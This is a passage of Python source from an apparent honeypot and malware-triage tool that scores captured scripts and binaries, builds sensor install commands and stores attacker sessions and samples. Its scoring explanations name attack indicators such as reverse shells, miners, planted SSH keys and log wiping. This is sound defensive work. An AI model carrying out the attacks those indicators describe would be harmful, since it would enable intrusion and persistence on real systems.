        score = min(100, score + 15)
    if ident["kind"] == "script" and not families and not hiding:
        installer = _installer_context(readable, cmd_lines, tags, script_analysis, deob)
        if installer:
            raw = sum(e["points"] for e in evidence)
            routine = sum(TAG_INFO[t]["weight"] for t in script_tags.get("tags", []) if t in ROUTINE_INSTALL_TAGS)
            arch = sum(e["points"] for e in evidence if e["label"] == "Multi-architecture loader")
            cut = max(0, routine - ROUTINE_INSTALL_CAP) + arch
            new = max(0, min(100, raw - cut))
            if new < score:
                evidence.append({"label": "Looks like a software installer", "points": new - score, "confidence": "heuristic",
                                 "source": "script structure",
                                 "explanation": "It " + ", ".join(installer[:4]) + ", and shows no reverse shell, miner, "
                                 "planted SSH key, password attack, log wiping, disabled defences, raw-IP download or "
                                 "hidden file. Installing services, downloading from named sites, making files "
                                 f"executable and cleaning up are what installers do, so together they count for at most "
                                 f"{ROUTINE_INSTALL_CAP} points. Static reading cannot prove the installer is trustworthy: "
                                 "check where it came from."})
                notes.append("Reads like a software installer (" + ", ".join(installer[:3]) + "), so its routine install "
                             "steps are scored low. Check that it came from the project it claims to be from.")
                score = new
    if archive:
        for path, _blob, a in archive_files:
            for fam in a["families"]:
                if fam not in families:
                    families.append(fam)
            for t in a["tags"]:
                if t not in tags:
                    tags.append(t)
        worst = max(archive_files, key=lambda x: x[2]["score"], default=None)
        if worst and worst[2]["score"] > score:
            evidence.append({"label": "Contains " + worst[2]["type"], "points": worst[2]["score"] - score,
                             "confidence": "heuristic", "source": "archive contents",
                             "explanation": f"The highest-scoring file inside is {worst[0]} ({worst[2]['score']})."})
            score = worst[2]["score"]
        if archive["bomb"]:
            evidence.append({"label": "Decompression bomb", "points": min(20, 100 - min(score, 100)),
                             "confidence": "heuristic", "source": "archive structure",
                             "explanation": f"Expands about {archive['ratio']} times its own size; built to exhaust "
                                            "the disk or memory of whatever unpacks it."})
            score = min(100, score + 20)
        notes.append(f"{archive['format']} archive with {len(archive['members'])} file"
                     f"{'' if len(archive['members']) == 1 else 's'} inside, unpacked in memory and analysed one by one.")
    if ent >= 7.2 and ident["kind"] != "archive":       # compressed data is always high-entropy
        evidence.append({"label": "High entropy", "points": min(10, 100 - min(score, 100)), "confidence": "heuristic",
                         "source": "byte statistics", "explanation": f"Entropy {ent}: possibly packed or encrypted."})
        score = min(100, score + 10)
    named = [f for f in families if f not in FLOORLESS_FAMILIES]
    if named and score < FAMILY_SCORE_FLOOR:
        # A file named as a known bot or miner family must not read as harmless. Family hints need family-specific
        # markers (see FAMILY_HINTS), so they are stronger than the command patterns that make up most of the score;
        # a Perl IRC bot or a miner's pool configuration has few shell commands to score.
        evidence.append({"label": "Known malware family", "points": FAMILY_SCORE_FLOOR - score, "confidence": "heuristic",
                         "source": "family hint",
                         "explanation": f"Named as {named[0]} by markers specific to that family, so it scores at least "
                                        f"{FAMILY_SCORE_FLOOR} however few commands it has."})
        score = FAMILY_SCORE_FLOOR
    if archive:
        iocs = {}
        for _path, _blob, a in archive_files:
            _merge_iocs(iocs, a["iocs"])
    else:
        iocs = script_analysis.get("iocs") or find_iocs(blob)
        if ident["kind"] in ("elf", "pe", "data"):
            _merge_iocs(iocs, find_iocs(address_strings(plain_text)))
            if stack["strings"]:
                found = find_iocs("\n".join(stack["strings"]))
                if not families:
                    found["domains"] = []           # half a word can look like a domain; trust it only in a named bot
                _merge_iocs(iocs, found)
        if hidden_strings:
            _merge_iocs(iocs, find_iocs(hidden_strings))
    # What identifies the program comes first: the start of a large program is only library function names.
    told_strings = (address_strings(plain_text, 30).split("\n") if ident["kind"] in ("elf", "pe", "data") else [])
    told_strings = [x[:300] for x in told_strings if x]
    out = {**h, "size": len(data), "kind": ident["kind"], "type": ident["detail"], "arch": ident.get("arch", ""),
           "entropy": ent, "families": families, "notes": notes, "tags": tags, "score": score, "rules_version": RULES_VERSION,
           "score_evidence": evidence,
           "score_explanation": "Static triage indicators add up to this score (capped at 100). It is not a probability or a malware verdict.",
           "iocs": iocs, "script_analysis": script_analysis,
           "strings": [] if archive else list(dict.fromkeys(markers + told_strings + strs))[:150]}
    if deob:
        out["deobfuscation"] = deob
    if tagged_lines:
        out["tagged_lines"] = tagged_lines
    if xor_tables:
        out["xor_tables"] = xor_tables
    if exploits:
        out["exploits"] = exploits
    if archive:
        out["archive"] = archive
    return out


def _session_deobfuscation(cmds: list[str]) -> dict | None:
    """Typed commands rewritten the way the shell reads them, when that reveals anything."""
    view = deobfuscation_view("\n".join(str(c) for c in cmds)[:scriptlook.MAX_INPUT])
    view.pop("_full", None)
    return view if view["changed"] and view["techniques"] else None


def decoded_view(text: str) -> list[dict]:
    """Content hidden by encoding in a script or in typed commands, decoded and described. The decoded bytes are data:
    they are classified with the same read-only rules as everything else and are never run."""
    out = []
    for b in staticlook.decode_blobs(text):
        d = b["data"]
        ident = identify(d)
        readable = ident["kind"] in ("script", "text", "web")
        item = {"how": b["how"], "line": b["line"], "encoded_chars": b["encoded_chars"], "size": len(d),
                "type": ident["detail"], "sha256": hashlib.sha256(d).hexdigest(), "tags": [], "iocs": [],
                "readable": readable, "text": inert_text(d[:20000]) if readable else hexdump(d[:256]),
                "truncated": len(d) > (20000 if readable else 256)}
        if readable:
            body = d[:200_000].decode("latin-1", "replace")
            tags = {t for line in body.splitlines()[:MAX_CMDS] for t in classify_command(line[:MAX_CMD_LEN])}
            item["tags"] = sorted(tags, key=lambda t: -TAG_INFO[t]["weight"])
            found = find_iocs(body, 10)
            item["iocs"] = [x["defanged"] for x in found["urls"] + found["ips"] + found["domains"]]
        out.append(item)
    return out


# ------------------------------------------------------------------ Add sensor: installer and one-line command
BASE_URL = re.compile(r"^(https?)://([A-Za-z0-9.-]{1,253}|\[[0-9A-Fa-f:]{2,45}\])(:\d{1,5})?$")


def clean_base_url(url: str) -> str | None:
    """The address the sensor will use to reach LanPulse, or None when it is not a plain http(s)://host[:port]."""
    url = str(url or "").strip().rstrip("/")
    return url if BASE_URL.match(url) else None


def cert_fingerprint(cert_path) -> str:
    """SHA-256 of the first certificate in a PEM file (what a sensor pins), or '' when there is none."""
    import ssl
    try:
        pem = pathlib.Path(cert_path).read_text(encoding="ascii", errors="ignore")
        m = re.search(r"-----BEGIN CERTIFICATE-----.+?-----END CERTIFICATE-----", pem, re.S)
        return hashlib.sha256(ssl.PEM_cert_to_DER_cert(m.group(0))).hexdigest() if m else ""
    except (OSError, ValueError):
        return ""


def installer_script(kind: str, tools_dir) -> str | None:
    """The installer for this kind of sensor with the forwarder and the FTP/web trap embedded, so one downloaded file is the
    whole install."""
    import base64
    name = "install-container.sh" if kind == "container" else "install-pi.sh"
    try:
        script = pathlib.Path(tools_dir, name).read_text(encoding="utf-8")
        parts = [('FORWARDER_B64=""', pathlib.Path(tools_dir, "lanpulse-forwarder.py").read_bytes()),
                 ('TRAP_B64=""', pathlib.Path(tools_dir, "lanpulse-trap.py").read_bytes())]
    except OSError:
        return None
    for placeholder, data in parts:
        if script.count(placeholder) != 1:
            return None
        script = script.replace(placeholder, placeholder[:-1] + base64.b64encode(data).decode() + '"', 1)
    return script


def install_command(url: str, key: str, kind: str, script: str, fingerprint: str, options=()) -> str:
    """One line to paste on the sensor. It downloads the installer, checks it against the hash shown here, then runs it."""
    sha = hashlib.sha256(script.encode()).hexdigest()
    insecure = "k" if url.startswith("https://") else ""        # LanPulse's certificate is self-signed; the hash below is the check
    return ("f=$(mktemp) && curl -fsS" + insecure + " '" + url + "/api/honeypot/sensor/installer?kind=" + kind + "' -o \"$f\""
            " && echo '" + sha + "  '\"$f\" | sha256sum -c - && sudo bash \"$f\" '" + url + "' '" + key + "' '" + fingerprint + "'"
            + "".join(" '" + o + "'" for o in options if SENSOR_WORD.match(o)))


# What the Add sensor "Customize" section can change. Only values that differ from the defaults travel in the command, as
# key=value words after the three usual arguments; the installers check them again before using them.
SENSOR_PROFILES = ("default", "debian12", "debian11", "ubuntu2204")      # what `uname -a` and the SSH banner claim
SENSOR_LOGINS = ("default", "any", "random", "weak")                      # which logins the honeypot lets in
SENSOR_HOSTNAME = re.compile(r"^[a-z]([a-z0-9-]{0,30}[a-z0-9])?$")
SENSOR_WORD = re.compile(r"^[a-z0-9_]{1,16}=[a-z0-9_-]{1,32}$")          # the only shape that can reach the shell


def sensor_options(raw, kind: str = "pi") -> list[str]:
    """The Customize settings from the Add sensor form, checked and turned into key=value words for the installer.
    Raises ValueError with a message for the person when a value is wrong. Nothing but [a-z0-9_=-] can come out, so the
    words are safe in a shell command. Container sensors ignore the disk settings (their files live in Docker volumes)."""
    if raw in (None, "", {}):
        return []
    if not isinstance(raw, dict):
        raise ValueError("The sensor settings must be an object")

    def num(key, label, lo, hi):
        v = raw.get(key)
        if v is None or v == "":
            return None
        if isinstance(v, bool) or not re.fullmatch(r"\d{1,6}", str(v).strip()):
            raise ValueError(f"{label} must be a whole number from {lo} to {hi}")
        n = int(str(v).strip())
        if not lo <= n <= hi:
            raise ValueError(f"{label} must be a whole number from {lo} to {hi}")
        return n

    def on(key):
        v = raw.get(key)
        return True if v is None or v == "" else (v if isinstance(v, bool) else str(v).lower() in ("on", "yes", "true", "1"))

    out = []
    ssh, telnet = on("ssh"), on("telnet")
    if not ssh and not telnet:
        raise ValueError("Turn on at least one of SSH and Telnet")
    if not ssh:
        out.append("ssh=off")
    if not telnet:
        out.append("telnet=off")
    sp = num("ssh_port", "The SSH port", 1024, 65535) if ssh else None            # a port typed for a service that is off is ignored
    tp = num("telnet_port", "The Telnet port", 1024, 65535) if telnet else None
    if ssh and sp is not None and sp != 2222:
        out.append(f"ssh_port={sp}")
    if telnet and tp is not None and tp != 2223:
        out.append(f"telnet_port={tp}")
    def off_by_default(key):
        v = raw.get(key)
        return False if v is None or v == "" else (v if isinstance(v, bool) else str(v).lower() in ("on", "yes", "true", "1"))

    ftp, web = off_by_default("ftp"), off_by_default("http")
    fp = num("ftp_port", "The FTP port", 1024, 65515) if ftp else None            # FTP also uses the 20 ports after it for uploads
    hp = num("http_port", "The web port", 1024, 65535) if web else None
    if ftp:
        out.append("ftp=on")
        if fp is not None and fp != 2121:
            out.append(f"ftp_port={fp}")
    if web:
        out.append("http=on")
        if hp is not None and hp != 2180:
            out.append(f"http_port={hp}")
    spans = [(n, a, b) for n, on_, a, b in (("SSH", ssh, sp or 2222, sp or 2222), ("Telnet", telnet, tp or 2223, tp or 2223),
                                           ("FTP", ftp, fp or 2121, (fp or 2121) + 20), ("web", web, hp or 2180, hp or 2180)) if on_]
    for i, (n1, a1, b1) in enumerate(spans):
        for n2, a2, b2 in spans[i + 1:]:
            if a1 <= b2 and a2 <= b1:
                raise ValueError(f"The {n1} and {n2} ports overlap" + (" (FTP uses its port and the 20 after it)" if "FTP" in (n1, n2) else ""))
    if ssh and telnet and (sp or 2222) == (tp or 2223):
        raise ValueError("The SSH and Telnet ports must be different")
    host = str(raw.get("hostname") or "").strip().lower()
    if host:
        if not SENSOR_HOSTNAME.match(host):
            raise ValueError("The hostname can use letters, digits and dashes, starts with a letter, and is up to 32 characters")
        if host != "svr04":
            out.append("hostname=" + host)
    for key, allowed, label in (("profile", SENSOR_PROFILES, "system"), ("login", SENSOR_LOGINS, "login behavior")):
        v = str(raw.get(key) or "").strip().lower()
        if v and v not in allowed:
            raise ValueError(f"Unknown {label}")
        if v and v != "default":
            out.append(f"{key}={v}")
    for key, label, lo, hi, pi_only in (("file_mb", "The largest file to keep", 1, 20, False), ("mem_mb", "The memory limit", 64, 4096, False),
                                        ("cpu_pct", "The CPU limit", 10, 100, False), ("keep_days", "Days to keep captures", 1, 365, True),
                                        ("disk_mb", "The disk limit", 100, 100000, True)):
        n = num(key, label, lo, hi)
        if n is None or (pi_only and kind == "container") or (key == "keep_days" and n == 30):
            continue
        out.append(f"{key}={n}")
    return out


YARA_INGEST_MAX = 4 * 1024 * 1024


class HoneyAnalysis:
    def __init__(self, nm, hp):
        self.nm, self.hp = nm, hp
        self.demo = bool(getattr(nm.args, "demo", False))
        d = nm.data_dir
        self.db = sqlite3.connect(str(d / ("demo-honeypot-sessions.db" if self.demo else "honeypot-sessions.db")),
                                  check_same_thread=False)
        self.db.execute("""CREATE TABLE IF NOT EXISTS sessions (
            id TEXT PRIMARY KEY, sensor TEXT, ip TEXT, port INTEGER, proto TEXT, start REAL, end REAL,
            client TEXT, hassh TEXT, logins TEXT, commands TEXT, files TEXT, tags TEXT, score INTEGER)""")
        self.db.execute("CREATE INDEX IF NOT EXISTS sess_t ON sessions(start)")
        self.db.execute("CREATE INDEX IF NOT EXISTS sess_ip ON sessions(ip)")
        self.db.execute("""CREATE TABLE IF NOT EXISTS samples (
            sha256 TEXT PRIMARY KEY, md5 TEXT, sha1 TEXT, size INTEGER, kind TEXT, type TEXT, entropy REAL,
            first_seen REAL, last_seen REAL, seen INTEGER, ips TEXT, urls TEXT, names TEXT, analysis TEXT, stored INTEGER)""")
        self.db.execute("CREATE TABLE IF NOT EXISTS session_intel (id TEXT PRIMARY KEY, sig TEXT, data TEXT)")
        self.db.execute("""CREATE TABLE IF NOT EXISTS sensors (
            id TEXT PRIMARY KEY, name TEXT, kind TEXT, key_hash TEXT UNIQUE, created REAL, last_seen REAL,
            last_ip TEXT, sessions INTEGER DEFAULT 0, files INTEGER DEFAULT 0)""")
        self.db.commit()
        self.lock = threading.Lock()
        self._rate: dict[str, list[float]] = {"session": [], "sample": []}
        self._added = 0
        self._touched: dict[str, float] = {}
        self.dir = d / ("demo-honeypot-samples" if self.demo else "honeypot-samples")
        self.yara = yaralook.YaraRules(d / "yara-rules")      # optional: only rule files the owner put there are used
        try:
            self.dir.mkdir(mode=0o700, exist_ok=True)
            os.chmod(self.dir, 0o700)
        except OSError:
            log.warning("could not create the honeypot sample folder", exc_info=True)
        try:
            self.prune()
        except Exception:
            log.debug("session prune skipped", exc_info=True)

    # -------------------------------------------------------- auth
    def key_ok(self, key: str) -> bool:
        return self.auth(key) is not None

    def auth(self, key: str):
        """Who is this key? A per-sensor key gives that sensor's row; the shared ingest key (older setups)
        gives {"id": "", "name": ""}; anything else gives None."""
        key = str(key or "")
        if not key:
            return None
        h = hashlib.sha256(key.encode()).hexdigest()
        with self.lock:
            r = self.db.execute("SELECT id, name FROM sensors WHERE key_hash=?", (h,)).fetchone()
        if r:
            return {"id": r[0], "name": r[1]}
        want = self.hp.cfg.get("ingest_key")
        if want and secrets.compare_digest(key.encode(), str(want).encode()):
            return {"id": "", "name": ""}
        return None

    # -------------------------------------------------------- sensors (Add sensor button)
    def add_sensor(self, name: str, kind: str) -> dict:
        """Makes a sensor with its own key. The key is shown once; only its hash is stored."""
        name = re.sub(r"[^A-Za-z0-9 ._-]", "", str(name or ""))[:40].strip() or "sensor"
        kind = kind if kind in ("pi", "container") else "pi"
        with self.lock:
            n = self.db.execute("SELECT COUNT(*) FROM sensors").fetchone()[0]
            if n >= MAX_SENSORS:
                raise ValueError("too many sensors; remove one first")
            sid = secrets.token_hex(4)
            key = "lps_" + secrets.token_urlsafe(24)
            self.db.execute("INSERT INTO sensors (id, name, kind, key_hash, created) VALUES (?,?,?,?,?)",
                            (sid, name, kind, hashlib.sha256(key.encode()).hexdigest(), time.time()))
            self.db.commit()
        return {"id": sid, "name": name, "kind": kind, "key": key}

    def sensors(self) -> list[dict]:
        with self.lock:
            rows = self.db.execute("SELECT id, name, kind, created, last_seen, last_ip, sessions, files FROM sensors "
                                   "ORDER BY created").fetchall()
        now = time.time()
        return [{"id": i, "name": n, "kind": k, "created": c, "last_seen": ls, "last_ip": lip or "", "sessions": ss or 0,
                 "files": ff or 0, "state": ("waiting" if not ls else "connected" if now - ls < 300 else "silent")}
                for i, n, k, c, ls, lip, ss, ff in rows]

    def revoke_sensor(self, sid: str) -> bool:
        with self.lock:
            cur = self.db.execute("DELETE FROM sensors WHERE id=?", (str(sid)[:16],))
            self.db.commit()
            return cur.rowcount > 0

    def touch(self, sid: str, ip: str = "", sessions: int = 0, files: int = 0):
        """Notes that a sensor spoke (also called by the periodic hello, so 'connected' shows before any attack)."""
        if not sid:
            return
        now = time.time()
        if not sessions and not files and now - self._touched.get(sid, 0) < 5:
            return                                       # a chatty (or hijacked) sensor can't make LanPulse write constantly
        self._touched[sid] = now
        with self.lock:
            self.db.execute("UPDATE sensors SET last_seen=?, last_ip=?, sessions=sessions+?, files=files+? WHERE id=?",
                            (time.time(), str(ip)[:45], sessions, files, sid))
            self.db.commit()

    # -------------------------------------------------------- ingest
    def _allow(self, kind: str) -> bool:
        now = time.time()
        with self.lock:
            q = [t for t in self._rate[kind] if now - t < 60]
            ok = len(q) < RATE[kind]
            if ok:
                q.append(now)
            self._rate[kind] = q
        return ok

    @staticmethod
    def _clean_str(x, n) -> str:
        return "".join(c for c in str(x if x is not None else "")[:n] if c == "\t" or c >= " " and c != "\x7f")

    def _own(self, ip: str) -> bool:
        """True when a session came from LanPulse's own address (its own scan reached the sensor)."""
        f = getattr(self.hp, "own_ip", None)
        try:
            return bool(f and f(ip))
        except Exception:
            return False

    def add_session(self, p: dict, quiet: bool = False) -> tuple[bool, str]:
        if not quiet and not self._allow("session"):
            return False, "rate limited"
        sid = re.sub(r"[^A-Za-z0-9_-]", "", str(p.get("session") or ""))[:40]
        ip = str(p.get("ip") or "").strip()[:45]
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            return False, "bad ip"
        if not sid:
            return False, "bad session id"
        proto = str(p.get("proto") or "").lower()
        proto = proto if proto in ("telnet", "ftp", "http") else "ssh"
        try:
            port = int(p.get("port") or 0)
            start = float(p.get("start") or time.time())
            end = float(p.get("end") or start)
        except (TypeError, ValueError):
            return False, "bad number"
        now = time.time()
        start = min(start, now + 60)
        end = max(start, min(end, now + 60))
        sensor = self._clean_str(p.get("sensor") or "pi-cowrie", 40)
        logins = []
        for x in (p.get("logins") or [])[:MAX_LOGINS]:
            if isinstance(x, dict):
                logins.append({"u": self._clean_str(x.get("u"), 64), "p": self._clean_str(x.get("p"), 64), "ok": bool(x.get("ok"))})
        cmds, budget = [], MAX_CMD_TOTAL
        for c in (p.get("commands") or [])[:MAX_CMDS]:
            if isinstance(c, str):
                c = self._clean_str(c, MAX_CMD_LEN if budget > 0 else 200)
                cmds.append(c)
                budget -= len(c)
        files = []
        for f in (p.get("files") or [])[:MAX_FILES]:
            if isinstance(f, dict) and HEX64.match(str(f.get("sha256") or "").lower()):
                files.append({"sha256": f["sha256"].lower(), "url": self._clean_str(f.get("url"), 300),
                              "name": self._clean_str(f.get("name"), 120), "dir": "upload" if f.get("dir") == "upload" else "download"})
        ca = analyze_commands(cmds)
        tags = list(ca["tags"])
        if any(x["ok"] for x in logins):
            tags.insert(0, "logged-in")
        own = self._own(ip)          # LanPulse's own scan of its own address reached the sensor's ports
        if own:
            tags.insert(0, "lanpulse-scan")
        score = min(100, ca["score"] + (20 if any(x["ok"] for x in logins) else 0) + (15 if files else 0))
        with self.lock:
            exists = self.db.execute("SELECT 1 FROM sessions WHERE id=?", (sid,)).fetchone()
            self.db.execute("INSERT OR REPLACE INTO sessions VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                            (sid, sensor, ip, port, proto, start, end, self._clean_str(p.get("client"), 120),
                             self._clean_str(p.get("hassh"), 40), json.dumps(logins), json.dumps(cmds), json.dumps(files),
                             json.dumps(tags), score))
            self.db.commit()
        try:
            self._intel_for([(sid, json.dumps(cmds))])      # ready for the Campaigns and C2 views
        except Exception:
            log.debug("session evidence cache skipped", exc_info=True)
        self._added += 1
        if self._added % 200 == 0:
            self.prune()
        if not exists and not quiet and not own:     # the first time we see a session it also becomes a headline hit for the dashboard
            first = next((x for x in logins), None)
            creds = f"{first['u']} / {first['p']}" if first else ""
            bits = [f"{len(logins)} login{'' if len(logins) == 1 else 's'}"]
            if cmds:
                bits.append(f"{len(cmds)} command{'' if len(cmds) == 1 else 's'}")
            if files:
                bits.append(f"{len(files)} file{'' if len(files) == 1 else 's'}")
            try:
                self.hp.record(ip, proto, port, creds, "session: " + ", ".join(bits), sensor)
            except Exception:
                log.exception("could not record the session headline")
        return True, "ok"

    def _scan_yara(self, data: bytes) -> dict:
        """Run bounded static YARA matching and label incomplete/unavailable scans explicitly."""
        try:
            status = self.yara.status()
            result = self.yara.scan(data)
            result["rules_fingerprint"] = status.get("fingerprint", "")
            result["scanned_at"] = time.time()
            result["scan_status"] = ("unavailable" if not result.get("available") else
                                     "no_rules" if not result.get("files") else
                                     "partial" if result.get("errors") else "complete")
            return result
        except Exception as exc:
            log.warning("YARA scan failed; captured sample is retained", exc_info=True)
            return {"available": False, "files": 0, "matches": [], "errors": [str(exc)[:160]],
                    "rules_fingerprint": "", "scanned_at": time.time(), "scan_status": "unavailable"}

    def add_sample(self, data: bytes, meta: dict, quiet: bool = False, _analysis: dict | None = None,
                   _parent: dict | None = None) -> tuple[bool, str]:
        if not data:
            return False, "empty"
        if len(data) > MAX_SAMPLE:
            return False, "too large"
        if not quiet and not self._allow("sample"):
            return False, "rate limited"
        children: list = []
        # Files inside an archive, and programs decoded from a script, become samples of their own (YARA, Ghidra,
        # their own view). They are analysed here once; a child is never unpacked again, so nesting can't loop.
        a = _analysis if _analysis is not None else analyze_sample(data, children=children)
        if _parent:
            a["from_archives"] = [_parent]
        # Persist static YARA results immediately so the dashboard and analyst share the same evidence.
        if len(data) <= YARA_INGEST_MAX:      # larger files are scanned the first time they are opened, so an upload is never held up
            a["yara"] = self._scan_yara(data)
        sha = a["sha256"]
        ip = str(meta.get("ip") or "")[:45]
        try:
            ipaddress.ip_address(ip)
        except ValueError:
            ip = ""
        url = self._clean_str(meta.get("url"), 300)
        name = self._clean_str(meta.get("name"), 120)
        now = time.time()
        path = self.dir / sha
        try:
            if not path.exists():
                tmp = self.dir / (sha + "." + secrets.token_hex(6) + ".tmp")     # unique: two uploads of one file can overlap
                fd = os.open(str(tmp), os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
                with os.fdopen(fd, "wb") as f:
                    f.write(data)
                os.replace(tmp, path)
        except OSError:
            log.warning("could not store a captured file", exc_info=True)
        stored = 1 if path.exists() else 0
        with self.lock:
            row = self.db.execute("SELECT seen, ips, urls, names, first_seen FROM samples WHERE sha256=?", (sha,)).fetchone()
            if row:
                prev = self.db.execute("SELECT analysis FROM samples WHERE sha256=?", (sha,)).fetchone()
                try:
                    prev_from = json.loads(prev[0] or "{}").get("from_archives") or []
                except (TypeError, ValueError, AttributeError):
                    prev_from = []
                merged = [p for p in prev_from if isinstance(p, dict)]
                for p in a.get("from_archives") or []:
                    if p not in merged:
                        merged.append(p)
                if merged:
                    a["from_archives"] = merged[:20]
                seen = row[0] + 1
                ips = sorted(set(json.loads(row[1] or "[]")) | ({ip} if ip else set()))[:30]
                urls = sorted(set(json.loads(row[2] or "[]")) | ({url} if url else set()))[:30]
                names = sorted(set(json.loads(row[3] or "[]")) | ({name} if name else set()))[:30]
                first = row[4]
            else:
                seen, ips, urls, names, first = 1, [ip] if ip else [], [url] if url else [], [name] if name else [], now
            self.db.execute("INSERT OR REPLACE INTO samples VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                            (sha, a["md5"], a["sha1"], a["size"], a["kind"], a["type"], a["entropy"], first, now, seen,
                             json.dumps(ips), json.dumps(urls), json.dumps(names), json.dumps(a), stored))
            self.db.commit()
        if not row and not quiet:
            try:
                self.nm.notify_plain("local_threats", f"pot-sample-{sha[:16]}", "Honeypot captured a new malware sample",
                                     f"{a['type']} ({a['size']} bytes), sha256 {sha[:16]}…"
                                     + (f", from {defang(url)}" if url else ""), 3)
            except Exception:
                log.debug("sample alert failed", exc_info=True)
        if not row and stored:
            ghidra = getattr(self.nm, "ghidra", None)
            if ghidra is not None:
                ghidra.maybe_auto(sha, a["kind"])
        label = name or (url.rsplit("/", 1)[-1] if url else "") or sha[:12]
        for path, blob, child in children[:MAX_CHILD_FILES]:
            if child["sha256"] == sha:
                continue                                    # an archive that contains itself
            try:
                self.add_sample(blob, {"ip": ip, "url": "", "name": f"{path[-80:]} (inside {label[:40]})"}, quiet=True,
                                _analysis=child, _parent={"sha256": sha, "path": path[:200]})
            except Exception:
                log.warning("could not keep a file found inside a captured sample", exc_info=True)
        self._prune_files()
        return True, sha

    def _prune_files(self):
        try:
            with self.lock:
                rows = self.db.execute("SELECT sha256, size FROM samples WHERE stored=1 ORDER BY last_seen DESC").fetchall()
                total, keep = 0, 0
                drop = []
                for sha, size in rows:
                    total += size
                    keep += 1
                    if keep > MAX_SAMPLES or total > MAX_STORE:
                        drop.append(sha)
                for sha in drop:
                    try:
                        (self.dir / sha).unlink()
                    except OSError:
                        pass
                    self.db.execute("UPDATE samples SET stored=0 WHERE sha256=?", (sha,))
                if drop:
                    self.db.commit()
        except Exception:
            log.debug("sample prune failed", exc_info=True)

    def prune(self):
        cut = time.time() - int(self.hp.cfg.get("retention_days") or RETENTION_DAYS) * 86400
        with self.lock:
            self.db.execute("DELETE FROM sessions WHERE start < ?", (cut,))
            self.db.execute("DELETE FROM sessions WHERE id IN (SELECT id FROM sessions ORDER BY start DESC LIMIT -1 OFFSET ?)",
                            (MAX_SESSIONS,))
            self.db.execute("DELETE FROM session_intel WHERE id NOT IN (SELECT id FROM sessions)")
            self.db.commit()

    # -------------------------------------------------------- views

    def _intel_for(self, rows) -> dict:
        """Per-session evidence for (session id, commands JSON) rows, computed once and then read from the cache."""
        rows = list(rows)
        if not rows:
            return {}
        ids = [sid for sid, _ in rows]
        cached = {}
        try:
            with self.lock:
                for i in range(0, len(ids), 500):
                    chunk = ids[i:i + 500]
                    cached.update((sid, (sig, data)) for sid, sig, data in self.db.execute(
                        "SELECT id, sig, data FROM session_intel WHERE id IN (%s)" % ",".join("?" * len(chunk)),
                        chunk).fetchall())
        except sqlite3.Error:            # no cache table (a bare store in tests): work it out without caching
            log.debug("session evidence cache unavailable", exc_info=True)
            return {sid: session_intel(_loads_list(raw)) for sid, raw in rows}
        out, fresh = {}, []
        for sid, raw in rows:
            sig = _intel_sig(raw)
            hit = cached.get(sid)
            if hit and hit[0] == sig:
                try:
                    out[sid] = json.loads(hit[1])
                    continue
                except (TypeError, ValueError):
                    pass
            data = session_intel(_loads_list(raw))
            out[sid] = data
            fresh.append((sid, sig, json.dumps(data)))
        if fresh:
            try:
                with self.lock:
                    self.db.executemany("INSERT OR REPLACE INTO session_intel VALUES (?,?,?)", fresh)
                    self.db.commit()
            except sqlite3.Error:
                log.debug("could not save session evidence", exc_info=True)
        return out

    def warm_intel(self):
        """Fill the per-session evidence cache in the background so the first Campaigns or C2 view is quick."""
        try:
            since = time.time() - 2160 * 3600
            with self.lock:
                rows = self.db.execute("SELECT id, commands FROM sessions WHERE start >= ? "
                                       "ORDER BY start DESC LIMIT 20000", (since,)).fetchall()
            for i in range(0, len(rows), 500):          # small batches keep the lock free for ingest and views
                self._intel_for(rows[i:i + 500])
        except Exception:
            log.debug("session evidence warm-up skipped", exc_info=True)

    def reanalyze_stale(self, pause: float = 0.05, stop: threading.Event | None = None) -> int:
        """Re-run the static analysis on stored files analysed by older rules, so the sample list shows the current
        family and score without each file being opened. Runs in the background at start-up, one file at a time.
        YARA, MalwareBazaar and archive links are kept from the stored analysis; nothing is scanned or looked up.
        Returns how many files were updated."""
        done = 0
        try:
            with self.lock:
                rows = self.db.execute("SELECT sha256, analysis FROM samples WHERE stored=1 ORDER BY last_seen DESC").fetchall()
            for sha, an in rows:
                if stop is not None and stop.is_set():
                    break
                try:
                    prev = json.loads(an or "{}")
                except ValueError:
                    prev = {}
                if prev.get("rules_version") == RULES_VERSION:
                    continue
                try:
                    data = (self.dir / sha).read_bytes()[:MAX_SAMPLE]
                except OSError:
                    continue
                if hashlib.sha256(data).hexdigest() != sha:
                    continue
                a = analyze_sample(data)
                with self.lock:
                    row = self.db.execute("SELECT analysis FROM samples WHERE sha256=?", (sha,)).fetchone()
                    if not row or row[0] != an:             # opened or captured again meanwhile: that copy is newer
                        continue
                    for k in ("yara", "malwarebazaar", "from_archives"):
                        if k in prev:
                            a[k] = prev[k]
                    apply_reputation(a)
                    self.db.execute("UPDATE samples SET analysis=? WHERE sha256=?", (json.dumps(a), sha))
                    self.db.commit()
                done += 1
                if pause:
                    time.sleep(pause)
        except Exception:
            log.debug("background re-analysis of captured files stopped", exc_info=True)
        if done:
            log.info("re-analysed %d captured file(s) with the current rules", done)
        return done

    def fingerprints(self, hours: int = 2160, limit: int = 10000) -> dict:
        """Read-only HASSH overview, grouped from the session records already collected."""
        since = time.time() - max(1, min(int(hours), 2160)) * 3600
        with self.lock:
            rows = self.db.execute(
                "SELECT id, ip, client, hassh, start, proto, port FROM sessions "
                "WHERE start >= ? AND hassh != '' ORDER BY start DESC LIMIT ?",
                (since, max(1, min(int(limit), 20000)))).fetchall()
        grouped = {}
        for sid, ip, client, hassh, started, proto, port in rows:
            fingerprint = str(hassh or "").strip().lower()
            if not fingerprint:
                continue
            item = grouped.setdefault(fingerprint, {
                "hassh": fingerprint, "sessions": 0, "ips": set(), "clients": {}, "services": {},
                "first_seen": started, "last_seen": started, "latest_session": sid,
            })
            item["sessions"] += 1
            if ip:
                item["ips"].add(ip)
            if client:
                item["clients"][client] = item["clients"].get(client, 0) + 1
            service = str(proto or "ssh").upper() + ":" + str(int(port or 0))
            item["services"][service] = item["services"].get(service, 0) + 1
            item["first_seen"] = min(item["first_seen"], started)
            item["last_seen"] = max(item["last_seen"], started)
        out = []
        for item in grouped.values():
            clients = sorted(item["clients"].items(), key=lambda x: (-x[1], x[0]))
            services = sorted(item["services"].items(), key=lambda x: (-x[1], x[0]))
            source_ips = sorted(item["ips"])
            countries = {}
            for source_ip in source_ips:
                geo = self.hp._geo(source_ip)
